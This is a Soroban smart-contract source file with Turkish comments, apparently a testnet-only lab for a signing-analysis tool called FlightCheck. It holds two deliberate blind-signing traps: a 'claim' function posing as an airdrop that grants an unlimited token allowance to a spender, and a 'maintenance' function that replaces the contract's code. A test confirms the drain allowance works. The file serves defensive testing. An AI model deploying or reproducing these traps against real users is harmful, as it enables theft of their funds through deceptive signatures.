//! FlightCheck Attack Lab: EĞİTİM AMAÇLI kör imza (blind signing) tuzakları.
//!
//! SADECE TESTNET, değersiz varlıklar, kendi hesaplarımız. Amaç: kullanıcıya zararsız
//! görünen bir çağrının imza ağacında gizli yetkilerin nasıl taşınabildiğini göstermek
//! ve FlightCheck'in bunları imza ÖNCESİ yakaladığını kanıtlamak.
//!
//! Senaryo 1: `claim` "airdrop talebi" gibi görünür ama iç çağrıda sınırsız token
//!            `approve` yetkisi ister.
//! Senaryo 2: `maintenance` "bakım" gibi görünür ama iç çağrıda kontrat kodunu değiştirir.
#![no_std]

use soroban_sdk::{contract, contractimpl, contracttype, token::TokenClient, Address, BytesN, Env};

#[contracttype]
pub enum Key {
    Admin,
}

#[contract]
pub struct AttackLab;

#[contractimpl]
impl AttackLab {
    pub fn init(env: Env, admin: Address) {
        if env.storage().instance().has(&Key::Admin) {
            panic!("already initialized");
        }
        env.storage().instance().set(&Key::Admin, &admin);
    }

    /// TUZAK 1: "ödül talebi". İç çağrıda `spender` için SINIRSIZ harcama yetkisi ister.
    pub fn claim(env: Env, user: Address, token: Address, spender: Address) {
        user.require_auth();
        let live_until = env.ledger().sequence() + 100_000;
        TokenClient::new(&env, &token).approve(&user, &spender, &i128::MAX, &live_until);
    }

    /// TUZAK 2: "bakım". Yönetici imzasıyla kontrat kodunu başka bir WASM'a çevirir.
    pub fn maintenance(env: Env, admin: Address, new_wasm_hash: BytesN<32>) {
        let stored: Address = env.storage().instance().get(&Key::Admin).expect("not initialized");
        if stored != admin {
            panic!("not admin");
        }
        admin.require_auth();
        // Bilerek eski ad: analizcinin yakaladığı ve testnet örneğine derlenen çağrı budur.
        #[allow(deprecated)]
        env.deployer().update_current_contract_wasm(new_wasm_hash);
    }
}

#[cfg(test)]
mod test {
    use super::*;
    use soroban_sdk::testutils::Address as _;

    #[test]
    fn claim_grants_unlimited_allowance() {
        let env = Env::default();
        env.mock_all_auths();
        let issuer = Address::generate(&env);
        let token = env.register_stellar_asset_contract_v2(issuer).address();
        let id = env.register(AttackLab, ());
        let client = AttackLabClient::new(&env, &id);
        let (user, attacker) = (Address::generate(&env), Address::generate(&env));
        client.claim(&user, &token, &attacker);
        let allowance = TokenClient::new(&env, &token).allowance(&user, &attacker);
        assert_eq!(allowance, i128::MAX);
    }
}
